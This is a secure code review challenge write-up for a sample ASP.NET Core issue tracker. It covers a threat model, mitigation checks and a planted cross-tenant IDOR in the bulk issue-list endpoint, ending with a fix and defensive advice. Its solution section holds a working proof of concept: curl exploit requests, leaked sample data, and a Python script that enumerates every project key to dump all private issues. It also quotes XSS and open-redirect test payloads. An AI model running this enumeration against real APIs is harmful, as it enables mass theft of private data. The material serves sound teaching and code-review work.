- **S2 — Markdown rendered to raw HTML** → **stored XSS**. `MarkdownRenderer.Render` returns an
  `HtmlString`, which Razor writes **without encoding**. Fed from every issue body, by any project
  member
  ([MarkdownRenderer.cs#L41-L46](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/MarkdownRenderer.cs#L41-L46),
  used in `Issue.cshtml`, `Issues.cshtml` and `_IssueForm.cshtml`).

- **S3 — Razor output of stored text** (`@issue.Title`, `@member.Name`, attributes like
  `href="/projects/@issue.ProjectKey/…"`) → **XSS**. Fed from titles, names, emails and keys
  (`Pages/**/*.cshtml`).

- **S4 — redirect to a request-supplied URL** (`LocalRedirect(ReturnUrl)` after login) → **open
  redirect**. Fed from the `ReturnUrl` query/form value
  ([Login.cshtml.cs#L27](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Pages/Login.cshtml.cs#L27)).

*(Loading an object by a user-supplied key is **not** a sink — it's an authorization concern, handled
under business logic in T5 and T9 below.)*

## 4 & 5. 🧩 Threat model & 🔍 mitigation review

### 🔓 Business-logic vulnerabilities

**T1 — Authentication** *(can a request act as a user it isn't, or keep acting after logout?)*
*Expected:* passwords stored as slow hashes, brute force throttled, every non-public route checks a
valid session, and logout revokes it. *Code:*

- **Password storage:** Identity's [`PasswordHasher`](https://learn.microsoft.com/en-us/dotnet/api/microsoft.aspnetcore.identity.passwordhasher-1)
  stores salted PBKDF2 hashes ([OWASP Password Storage](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html#pbkdf2)).
- **Brute force:** two layers. [Account lockout](https://learn.microsoft.com/en-us/aspnet/core/security/authentication/identity-configuration#lockout)
  (5 failures → 15 minutes, [Auth.cs#L29-L31](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Auth/Auth.cs#L29-L31)),
  plus the [rate limiter](https://learn.microsoft.com/en-us/aspnet/core/performance/rate-limit):
  when a request reaches `UseRateLimiter`, the `auth` policy counts POSTs per IP in a fixed
  one-minute window and answers `429` after 20
  ([Program.cs#L32-L40](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Program.cs#L32-L40)).
- **Who is calling:** `UseAuthentication` runs the policy scheme for every request. It forwards
  `/api` to the bearer handler, which only accepts an `Authorization: Bearer` value it can decrypt
  with its Data Protection key and whose expiry hasn't passed; everything else goes to the cookie
  handler. A cookie is ignored on `/api`, and a forged or tampered value simply fails to decrypt.
- **Is login required:** [`[Authorize]`](https://learn.microsoft.com/en-us/aspnet/core/security/authorization/simple)
  on the API controllers and `AuthorizeFolder` on the pages make `UseAuthorization` answer `401`
  (API) or redirect to `/login` (UI) when there is no user.
- **Logout:** the security stamp is rotated and re-checked on every request (Story 1, step 6).

Verified against the running app (a token used after logout, then lockout):

```bash
$ curl -s -X POST $B/api/auth/logout -H "Authorization: Bearer $T1"
{"message":"Logged out"}
$ curl -s -w ' %{http_code}\n' $B/api/projects -H "Authorization: Bearer $T1"
{"error":"Session is no longer valid"} 401
$ curl -s -w ' %{http_code}\n' $B/api/projects -H "Authorization: Bearer $T2"     # a second session, same user
{"error":"Session is no longer valid"} 401

# 6 wrong passwords in a row, then the right one
401 401 401 401 429 429
{"error":"Too many failed attempts. Try again later."} 429
```

**✅ Mitigated.** *(Minor, not findings: `409 Email already registered` and the `404` vs `403`
for unknown vs private projects let a user tell which emails and project keys exist; lockout lets
anyone who knows an email lock that account for 15 minutes; the cookie is `Secure` only when HTTPS
reaches the app.)*

**T2 — CSRF on cookie-authenticated routes**
*Expected:* a cross-site form can't make the victim's browser change data. *Code:* Razor Pages
[validate an antiforgery token on every POST](https://learn.microsoft.com/en-us/aspnet/core/security/anti-request-forgery#antiforgery-in-aspnet-core)
by default, and the form tag helper adds the hidden `__RequestVerificationToken` field to every
`<form method="post">`. When a POST arrives, the framework compares that field with the
`ticketee_csrf` cookie; a cross-site page can't read either value, so its forged POST is rejected with
`400`. The session cookie is also
[`SameSite=Lax`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie#samesitesamesite-value),
so browsers don't send it on cross-site POSTs at all
([OWASP CSRF](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)).
The API ignores cookies (bearer only), so it isn't CSRF-reachable
([Program.cs#L48-L52](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Program.cs#L48-L52),
[Auth.cs#L52-L63](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Auth/Auth.cs#L52-L63)).
Verified: a POST with a valid session cookie but no token returns `400`; a cookie-only call to
`/api/projects` returns `401`. **✅ Mitigated.**

```csharp
builder.Services.AddAntiforgery(o =>
{
    o.Cookie.Name = "ticketee_csrf";
    o.Cookie.SameSite = SameSiteMode.Strict;
});
```

**T3 — Invitations (function-level authorization)**
*Expected:* only the lead invites; only the invited person joins, once. *Code:* `InviteAsync` checks
`project.LeadId != userId` → `403`; the code is 128 bits from `RandomNumberGenerator`; acceptance
requires the invitation's email to match the caller's and is single-use through an atomic
`UPDATE … WHERE AcceptedAt IS NULL`
([Services.cs#L154-L189](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L154-L189),
[Stores.cs#L97-L119](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Stores/Stores.cs#L97-L119)).
**✅ Mitigated.**

```csharp
if (project.LeadId != userId) throw AppException.Forbidden("Only the project lead can send invitations");
...
if (!string.Equals(invitation.Email, user.Email ?? "", StringComparison.OrdinalIgnoreCase))
    throw AppException.Forbidden("This invitation was not issued to you");
```

**T4 — Mass assignment on issue create/update**
*Expected:* a client can't set `ProjectId`, `Key`, `ReporterId` or timestamps. *Code:* create binds to
a narrow `CreateIssueRequest` record
([model binding](https://learn.microsoft.com/en-us/aspnet/core/mvc/models/model-binding) only fills
the properties that record declares); `PATCH` reads six named fields from the JSON one by one; type,
priority and status are allow-listed; the assignee must be a project member; responses use DTOs
with no password hash or security stamp
([ApiControllers.cs#L209-L231](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Api/ApiControllers.cs#L209-L231),
[OWASP Mass Assignment](https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html)).
**✅ Mitigated.**

```csharp
if (body.TryGetPropertyValue("title", out var title)) { update.HasTitle = true; update.Title = title?.GetValue<string>(); }
if (body.TryGetPropertyValue("status", out var status)) { update.HasStatus = true; update.Status = status?.GetValue<string>(); }
// … body, type, priority, assigneeId — nothing else is read
```

**T5 — Object-level authorization on a single issue** *(IDOR by issue key)*
*Expected:* every route that takes an issue key checks that the caller can see the project **and**
that the issue belongs to it — the standard defence against
[IDOR / broken object-level authorization](https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html).
*Code:* `RequireAccessAsync` then `GetAsync` (`issue.ProjectId != project.Id` → `404`), reused by
the API get/patch, the issue page, edit, preview and board move
([Services.cs#L244-L250](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L244-L250)).
Verified as Mallory (member of her own project `COVE` only) against Alice's `SECR-001`:

```bash
$ curl -s -w " [%{http_code}]\n" $B/api/projects/SECR/issues/SECR-001 -H "Authorization: Bearer $MTOK"
{"error":"Forbidden"} [403]
$ curl -s -w " [%{http_code}]\n" $B/api/projects/COVE/issues/SECR-001 -H "Authorization: Bearer $MTOK"
{"error":"Issue not found"} [404]
```

**✅ Mitigated.**

### 💉 Source-to-sink (injection) vulnerabilities

**T6 — S1 SQL injection**
*Expected:* values reach the database as bound parameters, never concatenated into SQL. *Code:* all
queries are [LINQ](https://learn.microsoft.com/en-us/dotnet/csharp/linq/); EF Core sends every captured C# value as a parameter
([EF Core and SQL injection](https://learn.microsoft.com/en-us/ef/core/querying/sql-queries#passing-parameters)
— only the raw-SQL APIs like `FromSqlRaw` need care, and the code uses none of them;
[OWASP SQLi Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)).
`status` is also allow-listed first. Verified in the Postgres log, the issue-list query arrives as:

```sql
WHERE i."Key" = ANY ($1)
DETAIL:  parameters: $1 = '{SECR-001,SECR-002}'
```

and `?status=todo'--` returns `{"error":"Invalid status"}` (`400`). **✅ Mitigated.**

**T7 — S2/S3 stored XSS (Markdown and Razor output)**
*Expected:* user text can't become script. *Code:* three layers
([MarkdownRenderer.cs#L9-L46](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/MarkdownRenderer.cs#L9-L46),
[Program.cs#L86-L96](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Program.cs#L86-L96)):

- [Markdig](https://github.com/xoofx/markdig)'s `DisableHtml()` makes the parser treat raw HTML in the
  Markdown as plain text, so `<script>` comes out as `&lt;script&gt;`.
- [HtmlSanitizer](https://github.com/mganss/HtmlSanitizer) then parses the generated HTML and keeps only
  allow-listed tags, attributes and URL schemes. The app narrows the schemes to `http`, `https` and
  `mailto`, so a Markdown link like `[x](javascript:…)` loses its `href`, and `style` is removed.
- Everywhere else, Razor
  [HTML-encodes `@` output by default](https://learn.microsoft.com/en-us/aspnet/core/security/cross-site-scripting#html-encoding-using-razor),
  and the code has no `Html.Raw`. The
  [CSP](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy)
  `script-src 'self'` would block inline script even if something slipped through.

Verified: an issue whose title is `<b>t</b>` and whose body has a `javascript:` link, a raw
`<img onerror>` and a `javascript:` image renders as:

```html
<h3>&lt;b&gt;t&lt;/b&gt;</h3>
<p><a rel="noopener noreferrer nofollow" target="_blank">x</a> &lt;img src=x onerror=alert(1)&gt; <img alt="i"></p>
```

**✅ Mitigated.**

**T8 — S4 open redirect after login**
*Expected:* `ReturnUrl` can only point back into the app. *Code:*
[`Url.IsLocalUrl`](https://learn.microsoft.com/en-us/aspnet/core/security/preventing-open-redirects#islocalurl)
rejects absolute URLs and protocol-relative tricks like `//evil.example` or `/\evil.example`, and
`LocalRedirect` throws if it's given a non-local URL anyway
([Login.cshtml.cs#L27](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Pages/Login.cshtml.cs#L27),
[OWASP Unvalidated Redirects](https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html)).
Verified: logging in with `ReturnUrl=https://evil.example/` answers `302 Location: /projects`.
**✅ Mitigated.**

```csharp
return Url.IsLocalUrl(ReturnUrl) ? LocalRedirect(ReturnUrl) : Redirect("/projects");
```

### 🔓 Back to business logic: the issue list

**T9 — Tenant isolation on the issue list** *(can a member of one project read another project's
issues through the list?)*
*Expected:* like T5, every issue the list returns must belong to the project the caller was
authorized for. *Code:* `ListAsync` receives that project, but only uses it on one branch. When
`issueKeys` is present it calls `FindByKeysAsync(issueKeys)`, which filters **by key only**
([Services.cs#L231-L242](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L231-L242),
[Stores.cs#L133-L137](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Stores/Stores.cs#L133-L137)).
**❌ Not mitigated — this is the planted vulnerability.**

```csharp
// IssueService.ListAsync — `project` was authorized, but the issueKeys branch ignores it
if (issueKeys.Count > 0)
{
    return await _issues.FindByKeysAsync(issueKeys);
}
return await _issues.ListByProjectAsync(project.Id, status);

// IssueStore — the sibling queries filter on ProjectId; this one doesn't
public Task<List<Issue>> FindByKeysAsync(IReadOnlyCollection<string> keys) =>
    WithPeople().AsNoTracking()
        .Where(i => keys.Contains(i.Key))
```

---

# Part II: Solution

## 6. 🧪 The vulnerability & exploitation

- **Class:** Insecure Direct Object Reference / broken object-level authorization across tenants
  ([CWE-639: Authorization Bypass Through User-Controlled Key](https://cwe.mitre.org/data/definitions/639.html);
  [OWASP API1:2023 Broken Object Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/))
- **Root cause:** the `issueKeys` branch of `IssueService.ListAsync` drops the authorized project
  ([Services.cs#L236-L239](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L236-L239)),
  and `IssueStore.FindByKeysAsync` has no `ProjectId` filter
  ([Stores.cs#L133-L137](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Stores/Stores.cs#L133-L137))
- **Reachable by:** **any registered user**. Registration is open and creating a project makes you a
  member of something, which is all `RequireAccessAsync` asks for. Both the API
  (`GET /api/projects/{own}/issues?issueKeys=…`) and the UI's **Open selected** view
  (`/projects/{own}/issues?issueKeys=…`) hit it.

### 🧠 Why it works

The authorization check answers the question *"may this user see project X?"*, where X is the key in
the URL. The data query answers a different question: *"which issues have these keys?"*. Nothing
connects the two, so an attacker can satisfy the first with **their own** project and use the second
to pull **anyone's** issues.

![The exploit request](diagrams/06-exploit.png)

<sub>Diagram source: [Mermaid](diagrams/06-exploit.mmd) · [Excalidraw](diagrams/06-exploit.excalidraw)</sub>

The Postgres statement log for one exploit request shows it plainly. User 3 (Mallory) is checked
against project 3 (her own `COVE`), and then the issues are selected by key alone:

```sql
-- 1. RequireAccessAsync("COVE", 3): is user 3 the lead or a member of project 3?
SELECT EXISTS (SELECT 1 FROM projects AS p
  WHERE p."Id" = $1 AND (p."LeadId" = $2 OR EXISTS (
    SELECT 1 FROM project_members AS p0 WHERE p."Id" = p0."ProjectId" AND p0."UserId" = $2)))
DETAIL:  parameters: $1 = '3', $2 = '3'

-- 2. FindByKeysAsync(["SECR-001","SECR-002"]): no project condition at all
SELECT i."Key", i."AssigneeId", i."Body", … FROM issues AS i
  LEFT JOIN "AspNetUsers" AS a ON i."AssigneeId" = a."Id"
  INNER JOIN "AspNetUsers" AS a0 ON i."ReporterId" = a0."Id"
WHERE i."Key" = ANY ($1)
ORDER BY i."ProjectKey", i."Number"
DETAIL:  parameters: $1 = '{SECR-001,SECR-002}'
```

(The `keys.Contains(i.Key)` LINQ call is what Npgsql
[translates to `= ANY(array)`](https://www.npgsql.org/efcore/mapping/array.html). It is a safe,
parameterized query — this is not SQL injection; the query is simply missing a condition.)

Three details make it worse:

- **Keys are predictable.** A project key is the first four letters of the project's name, and issue
  numbers count up from `001`. `Secret Roadmap` is `SECR`, so its first issue is `SECR-001`.
- **The list takes up to 100 keys per request**
  ([Services.cs#L223-L229](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L223-L229)),
  so one request can probe 100 different projects at once.
- **Why it's easy to miss:** the route *does* call `RequireAccessAsync`, and the single-issue routes
  right next to it *do* compare `issue.ProjectId` (T5). The missing check is in the one branch that
  fetches several issues at once.

### 🚀 Exploitation steps / PoC

**Setup.** Two victims each have a private project, and the attacker has a throwaway one. All of it
is done through the public API:

```bash
B=http://localhost:3000; J='Content-Type: application/json'
reg(){ curl -s -X POST $B/api/auth/register -H "$J" -d "{\"email\":\"$1\",\"password\":\"$2\",\"name\":\"$3\"}" | jq -r .token; }

# Victims: Alice (Secret Roadmap → SECR) and Bob (Payroll Migration → PAYR)
AT=$(reg alice@acme.test alice-password Alice)
BT=$(reg bob@acme.test bob-password Bob)
curl -s -X POST $B/api/projects -H "$J" -H "Authorization: Bearer $AT" -d '{"name":"Secret Roadmap"}'
curl -s -X POST $B/api/projects/SECR/issues -H "$J" -H "Authorization: Bearer $AT" \
  -d '{"title":"Acquire Globex in Q2","body":"## Plan\nOffer **$45M**. Board vote on 12 Jan.","priority":"critical"}'
# … more issues in SECR and PAYR

# Attacker: Mallory registers and creates any project (→ COVE)
MTOK=$(reg mallory@evil.test mallory-password Mallory)
curl -s -X POST $B/api/projects -H "$J" -H "Authorization: Bearer $MTOK" -d '{"name":"Cover"}'
```

**Control: the normal routes block Mallory.**

```bash
$ curl -s -w " [%{http_code}]\n" $B/api/projects/SECR/issues/SECR-001 -H "Authorization: Bearer $MTOK"
{"error":"Forbidden"} [403]
$ curl -s -w " [%{http_code}]\n" "$B/api/projects/SECR/issues?issueKeys=SECR-001" -H "Authorization: Bearer $MTOK"
{"error":"Forbidden"} [403]
$ curl -s -w " [%{http_code}]\n" $B/api/projects/COVE/issues/SECR-001 -H "Authorization: Bearer $MTOK"
{"error":"Issue not found"} [404]
```

**Payload: ask *her own* project's list for Alice's keys.**

```bash
$ curl -s "$B/api/projects/COVE/issues?issueKeys=SECR-001,SECR-002" -H "Authorization: Bearer $MTOK" | jq
[
  {
    "key": "SECR-001",
    "projectId": 1,
    "projectKey": "SECR",
    "number": 1,
    "title": "Acquire Globex in Q2",
    "body": "## Plan\nOffer **$45M**. Board vote on 12 Jan.\n- [ ] Due diligence",
    "type": "story",
    "priority": "critical",
    "status": "todo",
    "assigneeId": null,
    "reporterId": 1,
    "createdAt": "2026-11-13T21:02:57.932329Z",
    "updatedAt": "2026-11-13T21:02:57.932329Z"
  },
  {
    "key": "SECR-002",
    "projectId": 1,
    "projectKey": "SECR",
    "number": 2,
    "title": "Layoffs in support team",
    "body": "Notify HR before the all-hands. Keep it quiet.",
    ...
  }
]
```

**The same thing in the web UI.** Opening Alice's project directly gives the 403 page:

![Mallory opening Alice's project directly gets 403 Forbidden](forbidden.png)

But loading Mallory's own project with the victims' keys in the address bar,
	`/projects/COVE/issues?issueKeys=SECR-001,SECR-002,SECR-003,PAYR-001,PAYR-002`, renders every
issue with its full Markdown description:

![Mallory's own project list showing Alice's and Bob's private issues](exploit-ui.png)

**Automation: dump the whole instance without knowing any project name.** Because one request
carries 100 keys, a short script can test `XXXX-001` for **every** possible four-letter project key
(26⁴ = 456,976 keys) in about 4,570 requests, then pull issues `001`–`100` of each project it finds.
It uses only the Python standard library and Mallory's token
([dump_issues.py](dump_issues.py)):

```python
def select(keys):                                   # one request: up to 100 keys through COVE's list
    qs = urllib.parse.urlencode({"issueKeys": ",".join(keys)})
    req = urllib.request.Request(f"{BASE}/api/projects/{OWN}/issues?{qs}",
                                 headers={"Authorization": f"Bearer {TOKEN}"})
    with urllib.request.urlopen(req) as resp:
        return json.load(resp)

# Stage 1: probe "<KEY>-001" for every 4-letter project key, 100 projects per request
candidates = ("".join(p) + "-001" for p in itertools.product(string.ascii_uppercase, repeat=4))
with ThreadPoolExecutor(max_workers=16) as pool:
    hits = [i for result in pool.map(select, batches(candidates)) for i in result]

# Stage 2: pull issues 001-100 of every project found, one request per project
for key in projects:
    for issue in select([f"{key}-{n:03d}" for n in range(1, 101)]): print(...)
```

```bash
$ python3 dump_issues.py http://localhost:3000 "$MTOK" COVE
[stage 1] 456,976 project keys probed in 4,569 requests (7s) -> projects found: PAYR, SECR
[stage 2] PAYR-001  high     Export salary bands  |  | Level | Band | |---|---| | L5 | $180k | | L6 | $230k |
[stage 2] PAYR-002  critical Rotate provider API key  |  Current key is in the vault under payroll/prod.
[stage 2] SECR-001  critical Acquire Globex in Q2  |  ## Plan Offer **$45M**. Board vote on 12 Jan. - [ ] Due diligence
[stage 2] SECR-002  high     Layoffs in support team  |  Notify HR before the all-hands. Keep it quiet.
[stage 2] SECR-003  medium   Pricing change for 2027  |  Raise Pro plan to $39/month.
```

**Impact:** any registered user can read the title, full Markdown description, type, priority,
status, assignee and reporter (names via the UI) of **every issue in every private project** on the
instance — without knowing project names and without any victim interaction. It is read-only: writes
go through `GetAsync` and stay scoped (T5).

## 7. 🛠️ Suggested fix

**Primary fix — scope the selection to the authorized project, in the store.** Make the project a
required argument of the query, so the filter can't be forgotten by this or any future caller:

```diff
 // Stores/Stores.cs
-public Task<List<Issue>> FindByKeysAsync(IReadOnlyCollection<string> keys) =>
+public Task<List<Issue>> FindByKeysAsync(int projectId, IReadOnlyCollection<string> keys) =>
     WithPeople().AsNoTracking()
-        .Where(i => keys.Contains(i.Key))
+        .Where(i => i.ProjectId == projectId && keys.Contains(i.Key))
         .OrderBy(i => i.ProjectKey).ThenBy(i => i.Number)
         .ToListAsync();

 // Services/Services.cs — ListAsync
-    return await _issues.FindByKeysAsync(issueKeys);
+    return await _issues.FindByKeysAsync(project.Id, issueKeys);
```

Verified with the fix applied: the same request returns only Mallory's own issue, and the full dump
finds nothing:

```bash
$ curl -s "$B/api/projects/COVE/issues?issueKeys=SECR-001,SECR-002,COVE-001" -H "Authorization: Bearer $MTOK" | jq -c "[.[].key]"
["COVE-001"]
$ python3 dump_issues.py http://localhost:3000 "$MTOK" COVE
[stage 1] 456,976 project keys probed in 4,569 requests (10s) -> projects found:
```

**Defense-in-depth (do these too — never rely on a single control):**

1. **Make unscoped lookups hard to write.** Give the store only project-scoped methods
   (`FindByKeyAsync(projectId, key)`, `FindByKeysAsync(projectId, keys)`), so every caller has to
   pass the project it authorized. `FindByKeyAsync(key)` + a later `ProjectId` comparison (T5) works
   today but is the same trap waiting to happen.
2. **Let the database layer enforce the tenant.** An
   [EF Core global query filter](https://learn.microsoft.com/en-us/ef/core/querying/filters) keyed on
   the current user's projects, or PostgreSQL
   [row-level security](https://www.postgresql.org/docs/current/ddl-rowsecurity.html), applies the
   condition to *every* query, including ones written later.
3. **Use resource-based authorization** for "may this user see this object":
   [ASP.NET Core resource-based authorization](https://learn.microsoft.com/en-us/aspnet/core/security/authorization/resourcebased)
   with an `IAuthorizationHandler<…, Issue>` checked on each returned object.
4. **Unguessable identifiers** (random IDs alongside the friendly key) raise the cost of enumeration
   — a **mitigation, not a fix**: the missing check is still the bug.
5. **Test for it.** An integration test where a member of project A requests project B's keys
   through every list/bulk route (expect `[]` or `403`) turns red the day a check goes missing.

## **Real world examples 🌍**

- **[Would you like an IDOR with that? Leaking 64 million McDonald's job applications](https://ian.sh/mcdonalds)**
  (Ian Carroll & Sam Curry, July 2025) — after getting into a test restaurant on McDonald's McHire
  hiring platform (Paradox.ai) with default `123456:123456` admin credentials, the researchers watched
  their own applicant's chat load through `PUT /api/lead/cem-xhr` with a numeric `lead_id` (about
  64,185,742). Decrementing it returned other applicants' names, emails, phone numbers, addresses,
  application history and a token to log in as them. Same lesson as Ticketee: the caller was
  authenticated as *a* tenant, the object lookup took a predictable ID from the request, and nothing
  checked that the object belonged to that tenant.

## **More resources** 📚

- [CWE-639: Authorization Bypass Through User-Controlled Key](https://cwe.mitre.org/data/definitions/639.html)
- [OWASP Insecure Direct Object Reference Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html)
  and [Authorization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html)
- [OWASP API Security Top 10 — API1:2023 Broken Object Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/)
- [PortSwigger Web Security Academy — IDOR](https://portswigger.net/web-security/access-control/idor)
  and [access control labs](https://portswigger.net/web-security/access-control)
- [ASP.NET Core resource-based authorization](https://learn.microsoft.com/en-us/aspnet/core/security/authorization/resourcebased)
  and [EF Core global query filters](https://learn.microsoft.com/en-us/ef/core/querying/filters)
- Same bug shape in an open-source Jira-like tracker:
  [Plane — "IDOR: Cross-Project Issue Date Modification via Bulk Update Endpoint" (CVE-2026-39374)](https://github.com/makeplane/plane/security/advisories/GHSA-4q54-h4x9-m329)
  — a bulk endpoint loaded issues with `Issue.objects.filter(id__in=issue_ids)` and no workspace or
  project filter, while the other issue endpoints filtered by both.

**Takeaway:** Checking access to the *container* in the URL is not the same as checking every
*object* you return. Whenever a request carries its own list of IDs — bulk, batch, "open selected",
export — the query that loads them must be scoped to the parent the caller was authorized for, and
the safest place to enforce that is the data layer, where no caller can forget it.
